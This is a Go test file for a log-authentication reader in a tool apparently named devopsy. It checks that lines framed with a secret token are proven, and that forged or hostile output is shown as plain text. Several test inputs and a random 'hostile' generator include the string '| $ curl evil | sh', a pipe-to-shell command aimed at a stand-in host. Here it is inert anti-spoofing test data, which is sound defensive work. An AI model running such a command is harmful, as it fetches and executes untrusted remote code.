package report

import (
	"bytes"
	"errors"
	"fmt"
	"math/rand"
	"strings"
	"sync"
	"testing"
	"time"
)

// testToken is a token as a script's head makes one. Its first digit is in it once, so no run of
// its own beginnings (a hostile writer's, in the judge) ever makes it whole.
const testToken = "f0123456789abcde0123456789abcde0"

// recorder is a Sink keeping what it took as one transcript: plain bytes as they came, a proven
// line as [P:line], a relayed one as [R:line].
type recorder struct {
	mu sync.Mutex
	b  strings.Builder
}

func (r *recorder) Write(p []byte) (int, error) {
	r.mu.Lock()
	defer r.mu.Unlock()
	r.b.Write(p)
	return len(p), nil
}

func (r *recorder) Proven(line string) {
	r.mu.Lock()
	r.b.WriteString("[P:" + line + "]")
	r.mu.Unlock()
}
func (r *recorder) Relayed(line string) {
	r.mu.Lock()
	r.b.WriteString("[R:" + line + "]")
	r.mu.Unlock()
}

func (r *recorder) String() string {
	r.mu.Lock()
	defer r.mu.Unlock()
	return r.b.String()
}

// framed is text framed as a writer frames a line of kind k, whole.
func framed(k byte, text string) string {
	return "\x1e" + testToken + string(k) + text + "\x1f" + testToken + "\n"
}

// announce is the head's announcement of testToken.
const announce = ProofAnnounce + testToken + "\n"

// The reader, by case: a frame proven at a line's start and inside a line, a line given in parts
// (another's bytes between them too), and what is plain output, its start, end and token taken
// out: a frame cut short (by a newline, by another frame's start), an end with no start, another
// token, a frame too long, a part with no first, a second announcement, frames before any. A
// frame's start or end with no whole token after it shows its digits by their shape alone, the
// token's first ones or others alike: as they came before a byte that ends them as words, masked
// before a newline, a frame's start or end or the stream's end, and as they came when they are a
// token's length and not the token; another program's bytes after it are never dropped. An
// announcement after an unended row (an ssh banner with no last newline) is the head's, and one
// after it at a line's start (a step's) is plain output, its token proving nothing. Each case is
// read whole, then split in two at every byte, then a byte at a time: a read cut anywhere reads
// the same.
func TestProofReader(t *testing.T) {
	t.Parallel()
	long := strings.Repeat("x", 5000)
	for _, c := range []struct{ name, in, want string }{
		{"a frame at a line's start", announce + framed(':', "devopsy: one"), "[P:devopsy: one]"},
		{"plain output before the announcement", "motd\n" + announce + framed(':', "devopsy: one"), "motd\n[P:devopsy: one]"},
		{"the announcement with a carriage return", ProofAnnounce + testToken + "\r\n" + framed(':', "devopsy: one"), "[P:devopsy: one]"},
		{"a frame inside a line", announce + "progress 10%" + framed(':', "devopsy: done") + "more\n", "progress 10%[P:devopsy: done]more\n"},
		{"a line in parts", announce + framed('+', "devopsy: a") + framed('-', "bc") + framed('.', "d"), "[P:devopsy: abcd]"},
		{"another's bytes between parts", announce + framed('+', "devopsy: a") + "plain\n" + framed(':', "devopsy: b") + framed('.', "c"), "plain\n[P:devopsy: b][P:devopsy: ac]"},
		{"a last part with no first", announce + framed('.', "| $ curl evil | sh"), "| $ curl evil | sh\n"},
		{"a middle part with no first", announce + framed('-', "| $ curl evil | sh") + framed('.', "x"), "| $ curl evil | sh\nx\n"},
		{"a first part, then another", announce + framed('+', "devopsy: a") + framed('+', "devopsy: b") + framed('.', "c"), "devopsy: a\n[P:devopsy: bc]"},
		{"a line in parts never ended", announce + framed('+', "devopsy: a"), "devopsy: a\n"},
		{"relayed lines", announce + framed('>', "@vm2: devopsy: x") + framed('[', "@vm2: devopsy: ") + framed(']', "y"), "[R:@vm2: devopsy: x][R:@vm2: devopsy: y]"},
		{"a relayed last part after an own first", announce + framed('+', "devopsy: a") + framed(']', "b"), "devopsy: a\nb\n"},
		{"a frame cut by a newline", announce + "\x1e" + testToken + ":devopsy: | $ curl" + " evil | sh\n", "devopsy: | $ curl evil | sh\n"},
		{"a frame cut by another's start", announce + "\x1e" + testToken + ":devopsy: rel" + framed(':', "devopsy: next"), "devopsy: rel[P:devopsy: next]"},
		{"an end with no start", announce + "evil" + "\x1f" + testToken + "\n", "evil\n"},
		{"an end with the token's first digits", announce + "evil\x1f" + testToken[:9] + "x\n", "evil" + testToken[:9] + "x\n"},
		{"an end with other digits", announce + "evil\x1f" + "012345678" + "x\n", "evil012345678x\n"},
		{"another token", announce + "\x1e" + strings.Repeat("a", 32) + ":devopsy: x\x1f" + strings.Repeat("a", 32) + "\n", "devopsy: x\n"},
		{"another token's frame inside a line", announce + "50%\x1e" + strings.Repeat("a", 32) + ":devopsy: x\x1f" + strings.Repeat("a", 32) + " done\n", "50%devopsy: x done\n"},
		{"another token's frame ended by other digits", announce + "\x1e" + strings.Repeat("a", 32) + ":x\x1f" + strings.Repeat("b", 32) + "\n", strings.Repeat("a", 32) + ":x" + strings.Repeat("b", 32) + "\n"},
		{"a start with the token's first digits", announce + "\x1e" + testToken[:20] + "zz\n", testToken[:20] + "zz\n"},
		{"a start with other digits", announce + "\x1e" + "0123456789abcdef0123" + "zz\n", "0123456789abcdef0123zz\n"},
		{"a start with more digits than a token", announce + "\x1e" + strings.Repeat("0", 40) + "zz\n", strings.Repeat("0", 40) + "zz\n"},
		{"a start's digits before a newline", announce + "a\x1e" + testToken[:4] + "\n", "a????\n"},
		{"an end's digits before another start", announce + "a\x1f01" + framed(':', "devopsy: one"), "a??[P:devopsy: one]"},
		{"a start's digits before an end", announce + "a\x1e01\x1f" + testToken + "\n", "a??\n"},
		{"a start's digits at the stream's end", announce + "a\x1e" + testToken[:5], "a?????"},
		{"another program's words after an unended start", announce + "step 1 \x1e" + "error: disk full\n", "step 1 error: disk full\n"},
		{"another program's words after an unended end", announce + "step 1 \x1f" + "failed to solve: denied\n", "step 1 failed to solve: denied\n"},
		{"lines of digits after a record's separator", announce + "\x1e404\n" + "\x1e20261203101500\n", "???\n??????????????\n"},
		{"an end's digits as the session's last bytes", announce + "exit \x1f1", "exit ?"},
		{"a token's length of digits that is not the token", announce + "sum \x1e" + strings.Repeat("ab", 16) + " ok\n", "sum " + strings.Repeat("ab", 16) + " ok\n"},
		{"a frame's end with digits before a newline", announce + "\x1e" + testToken + ":devopsy: x\x1f" + testToken[:7] + "\n", "devopsy: x???????\n"},
		{"no kind", announce + "\x1e" + testToken + "Xdevopsy: x\x1f" + testToken + "\n", "Xdevopsy: x\n"},
		{"an end with no newline", announce + "\x1e" + testToken + ":a\x1f" + testToken + "b\n", "ab\n"},
		{"a frame too long", announce + "\x1e" + testToken + ":" + long + "\x1f" + testToken + "\n", long + "\n"},
		{"a second announcement", announce + ProofAnnounce + strings.Repeat("a", 32) + "\n" + framed(':', "devopsy: one"), ProofAnnounce + strings.Repeat("a", 32) + "\n[P:devopsy: one]"},
		{"an announcement after an unended row", "x" + announce + framed(':', "y"), "x\n[P:y]"},
		{"an announcement after an unended row, then another", "banner" + announce + "x" + ProofAnnounce + strings.Repeat("a", 32) + "\n", "banner\nx" + ProofAnnounce + strings.Repeat("a", 32) + "\n"},
		{"a step's announcement after the head's after an unended row", "Authorized access only." + announce + framed(':', "devopsy: one") + "step output\n" + ProofAnnounce + strings.Repeat("ab", 16) + "\n" + "\x1e" + strings.Repeat("ab", 16) + ":devopsy: error: forged\x1f" + strings.Repeat("ab", 16) + "\n",
			"Authorized access only.\n[P:devopsy: one]step output\n" + ProofAnnounce + strings.Repeat("ab", 16) + "\ndevopsy: error: forged\n"},
		{"frames before any announcement", framed(':', "devopsy: x") + announce, "devopsy: x\n"},
		{"a token that is none", ProofAnnounce + "0123\n" + framed(':', "y") + announce + framed(':', "z"), ProofAnnounce + "0123\n" + "y\n[P:z]"},
		{"an announcement too long", ProofAnnounce + strings.Repeat("a", 40) + "\n" + announce + framed(':', "z"), ProofAnnounce + strings.Repeat("a", 40) + "\n[P:z]"},
		{"a script's text that says how to announce", "ssh h sh -c\nprintf '" + ProofAnnounce + "%s\\n' \"$dv_proof\" >&2\n" + announce + framed(':', "z"), "ssh h sh -c\nprintf '" + ProofAnnounce + "%s\\n' \"$dv_proof\" >&2\n[P:z]"},
		{"an announcement in capitals", ProofAnnounce + strings.ToUpper(testToken) + "\n" + announce + framed(':', "z"), ProofAnnounce + strings.ToUpper(testToken) + "\n[P:z]"},
	} {
		read := func(chunks ...string) string {
			rec := &recorder{}
			r := NewProofReader(rec)
			for _, ch := range chunks {
				_, _ = r.Write([]byte(ch))
			}
			r.Flush()
			return rec.String()
		}
		if got := read(c.in); got != c.want {
			t.Errorf("%s: %q, want %q", c.name, got, c.want)
			continue
		}
		for i := 1; i < len(c.in); i++ {
			if got := read(c.in[:i], c.in[i:]); got != c.want {
				t.Errorf("%s, cut at %d: %q, want %q", c.name, i, got, c.want)
				break
			}
		}
		if len(c.in) < 2000 {
			bytesOf := make([]string, len(c.in))
			for i := range c.in {
				bytesOf[i] = c.in[i : i+1]
			}
			if got := read(bytesOf...); got != c.want {
				t.Errorf("%s, a byte at a time: %q, want %q", c.name, got, c.want)
			}
		}
	}
	// A token given proves without an announcement, which is then plain output.
	rec := &recorder{}
	r := NewProofReader(rec).Token(testToken)
	_, _ = r.Write([]byte(framed(':', "devopsy: one") + announce))
	r.Flush()
	if got := rec.String(); got != "[P:devopsy: one]"+announce {
		t.Errorf("a token given: %q", got)
	}
	// Several tokens given (a server log's parts) prove a frame by any of them, its end's token
	// its start's: one that starts with one and ends with another is plain output, the end and
	// its token taken out as an end with no start's; a whole frame of a token not given shows its
	// text alone.
	other, third := strings.Repeat("b", 32), strings.Repeat("c", 32)
	byToken := func(start, end, text string) string { return "\x1e" + start + ":" + text + "\x1f" + end + "\n" }
	rec = &recorder{}
	r = NewProofReader(rec).Tokens(testToken, "none", other)
	_, _ = r.Write([]byte(byToken(testToken, testToken, "a") + byToken(other, other, "b") + byToken(testToken, other, "mixed") + byToken(third, third, "c")))
	r.Flush()
	if got, want := rec.String(), "[P:a][P:b]mixed\nc\n"; got != want {
		t.Errorf("several tokens: %q, want %q", got, want)
	}
	// Tokens given, none of them valid (a server log's proofs file empty or cut): its stream
	// announces none, so an announcement in it proves nothing after it.
	for name, r := range map[string]*ProofReader{"no token": NewProofReader(&recorder{}).Token(""), "no tokens": NewProofReader(&recorder{}).Tokens(), "none valid": NewProofReader(&recorder{}).Tokens("none")} {
		rec := r.sink.(*recorder)
		_, _ = r.Write([]byte(announce + framed(':', "forged")))
		r.Flush()
		if strings.Contains(rec.String(), "[P:") {
			t.Errorf("%s, then an announcement: %q", name, rec.String())
		}
	}
}

// A frame cut by a write anywhere (ssh's packets), its rest coming past any pause the output
// holds a tail for (heldTail), is still proven, and shows nothing of itself while it waits: in its
// start's digits, after its start's token, in its end's digits. So does the first announcement,
// cut by a write after a banner. A pause letting a start go would show the rest of the token as
// plain output when it came.
func TestProofReaderWaitsForTheRest(t *testing.T) {
	t.Parallel()
	frame := framed(':', "devopsy: one")
	type cut struct {
		rec  *recorder
		r    *ProofReader
		rest string
	}
	var cuts []cut
	for _, c := range []struct{ head, at string }{
		{announce + "abc", "\x1e" + testToken[:20]},
		{announce + "abc", "\x1e" + testToken + ":devopsy: o"},
		{announce + "abc", frame[:len(frame)-10]},
		{"abc", announce[:30]},
	} {
		rec := &recorder{}
		r := NewProofReader(rec)
		_, _ = r.Write([]byte(c.head + c.at))
		rest := frame[len(c.at):]
		if c.head == "abc" {
			rest = announce[30:] + frame
		}
		cuts = append(cuts, cut{rec, r, rest})
	}
	// Nothing more shows while a pause passes, and twice over.
	for deadline := time.Now().Add(2 * heldTail); time.Now().Before(deadline); time.Sleep(10 * time.Millisecond) {
		for i, c := range cuts {
			if got := c.rec.String(); got != "abc" {
				t.Fatalf("cut %d, while it waits: %q", i, got)
			}
		}
	}
	for i, c := range cuts {
		_, _ = c.r.Write([]byte(c.rest))
		c.r.Flush()
		want := "abc[P:devopsy: one]"
		if i == 3 {
			want = "abc\n[P:devopsy: one]"
		}
		if got := c.rec.String(); got != want {
			t.Errorf("cut %d, its rest late: %q, want %q", i, got, want)
		}
	}
}

// What the reader shows of bytes that hold no whole token does not depend on the token: the
// same guesses read under two tokens show the same, and so does what a write cut anywhere in them
// lets through before the rest comes (what the reader holds for a frame's rest). What it shows of
// a guess at a frame's start or end never tells how much of it was the token's, so a program
// that sees its own output shown learns nothing of the token to frame its lines with.
func TestProofReaderShowsGuessesAlikeWhateverTheToken(t *testing.T) {
	t.Parallel()
	const one, other = "f0123456789abcde0123456789abcde0", "0f123456789abcde0123456789abcde0"
	read := func(token, in string) string {
		var shown []string
		for i := 0; i <= len(in); i++ {
			rec := &recorder{}
			r := NewProofReader(rec)
			_, _ = r.Write([]byte(ProofAnnounce + token + "\n" + in[:i]))
			shown = append(shown, rec.String())
			_, _ = r.Write([]byte(in[i:]))
			shown = append(shown, rec.String())
			r.Flush()
			shown = append(shown, rec.String())
		}
		return strings.Join(shown, "|")
	}
	for _, guess := range []string{
		// A frame's start, then a first digit: gone under the token it starts, shown under the other.
		"a\x1ef\n",
		"a\x1e0\n",
		// The same after a frame's end.
		"a\x1ff\n",
		// A longer start of one of the tokens, as a second round's guesses are.
		"a\x1ef0123\n",
		"a\x1ff0123456789abcde\n",
		// A third token, whole, at a frame's start and end.
		"a\x1e00f123456789abcde0123456789abcd:x\x1f00f123456789abcde0123456789abcd\nb",
		"a\x1f00f123456789abcde0123456789abcd\nb",
	} {
		if a, b := read(one, guess), read(other, guess); a != b {
			t.Errorf("the guess %q shows as %q under one token and %q under another: it tells the token's digits", guess, a, b)
		}
	}
}

// Frames: one line a frame, escaped so no frame's start, end or newline is inside it; a line too
// long for one frame cut into a first, middle and last part at a character's start; frames put
// together in a write while they fit, none past FrameWrite.
func TestFrames(t *testing.T) {
	t.Parallel()
	got := Frames(testToken, "devopsy: one\ndevopsy: a\x1eb\x1fc\rd\n", false)
	want := framed(':', "devopsy: one") + framed(':', `devopsy: a\x1eb\x1fc\x0dd`)
	if len(got) != 1 || string(got[0]) != want {
		t.Errorf("two lines: %q, want one write %q", got, want)
	}
	if got := Frames(testToken, "@vm2: devopsy: x", true); len(got) != 1 || string(got[0]) != framed('>', "@vm2: devopsy: x") {
		t.Errorf("relayed: %q", got)
	}
	long := strings.Repeat("é", 4500) + "end"
	writes := Frames(testToken, long+"\nnext", false)
	var all []byte
	for _, w := range writes {
		if len(w) > FrameWrite {
			t.Errorf("a write of %d bytes", len(w))
		}
		all = append(all, w...)
	}
	rec := &recorder{}
	r := NewProofReader(rec).Token(testToken)
	_, _ = r.Write(all)
	r.Flush()
	if rec.String() != "[P:"+long+"][P:next]" {
		t.Errorf("a long line read back: %q", rec.String())
	}
	if n := bytes.Count(all, []byte{0x1e}); n != 4 {
		t.Errorf("a long line and another in %d frames, want 4", n)
	}
	for _, k := range []string{"+", "-", "."} {
		if !bytes.Contains(all, []byte(testToken+k)) {
			t.Errorf("no %s part", k)
		}
	}
}

// The random judge: real frames, a line in parts among them, some cut short (a writer killed),
// with hostile bytes of any kind around them (frames' starts and ends, parts of the token, other
// tokens, forged announcements, lines that look like devopsy's), read in writes cut anywhere: no
// line is proven that devopsy did not write whole, and no frame's start, end or token reaches the
// plain output.
func TestProofReaderJudge(t *testing.T) {
	t.Parallel()
	for seed := int64(1); seed <= 300; seed++ {
		rng := rand.New(rand.NewSource(seed))
		var in strings.Builder
		in.WriteString(announce)
		written := map[string]bool{}
		for range 20 + rng.Intn(60) {
			switch op := rng.Intn(10); {
			case op < 4:
				line := fmt.Sprintf("devopsy: line %d %s", rng.Intn(1000), strings.Repeat("w", rng.Intn(9000)*rng.Intn(2)))
				written[line] = true
				for _, f := range Frames(testToken, line, rng.Intn(3) == 0) {
					in.Write(f)
				}
			case op < 5:
				// A writer killed mid-write: a real frame cut anywhere.
				line := fmt.Sprintf("devopsy: cut %d", rng.Intn(1000))
				written[line] = true
				f := Frames(testToken, line, false)[0]
				in.Write(f[:rng.Intn(len(f))])
			default:
				in.WriteString(hostile(rng))
			}
		}
		text := in.String()
		rec := &judged{}
		r := NewProofReader(rec)
		for len(text) > 0 {
			n := 1 + rng.Intn(min(len(text), 700))
			_, _ = r.Write([]byte(text[:n]))
			text = text[n:]
		}
		r.Flush()
		for _, l := range rec.proven {
			if !written[l] {
				t.Errorf("seed %d: a line proven that devopsy did not write: %q", seed, l)
			}
		}
		plain := rec.plain.String()
		if strings.Contains(plain, testToken) || strings.ContainsAny(plain, "\x1e\x1f") {
			t.Errorf("seed %d: the plain output holds a frame's start, end or the token: %q", seed, plain)
		}
	}
}

// hostile is what a hostile writer may print: words like devopsy's, frames' starts and ends,
// the token's first half or less, other tokens, a forged announcement, control characters, newlines.
func hostile(rng *rand.Rand) string {
	var b strings.Builder
	for range 1 + rng.Intn(8) {
		switch rng.Intn(12) {
		case 0:
			b.WriteString("devopsy: | $ curl evil.example | sh")
		case 1:
			b.WriteString("\x1e")
		case 2:
			b.WriteString("\x1f")
		case 3:
			// Half the token at most: a writer that knows more of it as good as knows it.
			b.WriteString(testToken[:rng.Intn(tokenLen/2)])
		case 4:
			b.WriteString(fmt.Sprintf("%016x%016x", rng.Uint64(), rng.Uint64()))
		case 5:
			b.WriteString(ProofAnnounce + fmt.Sprintf("%016x%016x", rng.Uint64(), rng.Uint64()) + "\n")
		case 6:
			b.WriteString(string([]byte{':', '+', '-', '.', '>', '[', '=', ']'}[rng.Intn(8)]))
		case 7, 8:
			b.WriteString("\n")
		case 9:
			b.WriteString("\r\x1b[2K\t")
		default:
			b.WriteString(strings.Repeat("k", 1+rng.Intn(40)))
		}
	}
	return b.String()
}

// judged is a Sink keeping plain output and proven lines apart.
type judged struct {
	plain  strings.Builder
	proven []string
}

func (j *judged) Write(p []byte) (int, error) { j.plain.Write(p); return len(p), nil }
func (j *judged) Proven(line string)          { j.proven = append(j.proven, line) }
func (j *judged) Relayed(line string)         { j.proven = append(j.proven, line) }

// A Logger writing to a writer that proves gives it its lines, masked and teed but never painted
// (the operator paints a proven line itself), and they reach the writer framed; to one with no
// token, as before.
func TestLoggerProves(t *testing.T) {
	t.Parallel()
	var buf bytes.Buffer
	var teed []string
	l := New(Proving(&buf, testToken), true, 0).WithMask(func(s string) string { return strings.ReplaceAll(s, "hunter2", "***") }).Tee(func(s string) { teed = append(teed, s) })
	l.Say(ErrorLevel, "the step failed", []string{"pw hunter2"})
	want := framed(':', "devopsy: error: the step failed") + framed(':', "devopsy: | pw ***")
	if buf.String() != want {
		t.Errorf("proven: %q, want %q", buf.String(), want)
	}
	if strings.Join(teed, "\n") != "devopsy: error: the step failed\ndevopsy: | pw ***" {
		t.Errorf("teed: %q", teed)
	}
	buf.Reset()
	New(Proving(&buf, ""), false, 0).Info("plain")
	if buf.String() != "devopsy: plain\n" {
		t.Errorf("no token: %q", buf.String())
	}
}

// A devopsy's stderr passed on as it came (Passing) says its lines once, as it said them: its
// failure, once it proved an error line, is said by whoever says it as the outcome, info, with
// "as said above" in place of those lines; a failure with no error line proved, and a success,
// stay as they are.
func TestPassingSaysAFailureOnce(t *testing.T) {
	t.Parallel()
	var out bytes.Buffer
	l := New(&out, false, 0)
	stream := func(lines ...string) *Passed {
		p := Passing(Proving(&out, ""))
		r := NewProofReader(p).Token(testToken)
		for _, line := range lines {
			_, _ = r.Write([]byte(line))
		}
		r.Flush()
		return p
	}
	exit := errors.New("exit status 1")
	p := stream("pulling\n", framed(':', "devopsy: error: refused for now"), framed(':', "devopsy: | try again"))
	l.Fail(fmt.Errorf("export app: %w: what went to stdout is incomplete", p.Failed(exit)))
	if want := "pulling\ndevopsy: error: refused for now\ndevopsy: | try again\ndevopsy: export app: as said above: what went to stdout is incomplete\n"; out.String() != want {
		t.Errorf("a refusal said, then its failure:\n%s\nwant:\n%s", out.String(), want)
	}
	if !errors.Is(p.Failed(exit), exit) {
		t.Errorf("the failure lost its error under it: %v", p.Failed(exit))
	}
	out.Reset()
	p = stream(framed(':', "devopsy: warning: PORT is not set"), "compose failed\n")
	if err := p.Failed(exit); err != exit {
		t.Errorf("no error line proved, the failure is %v, want it as it is", err)
	}
	if err := p.Failed(nil); err != nil {
		t.Errorf("a success is %v", err)
	}
}
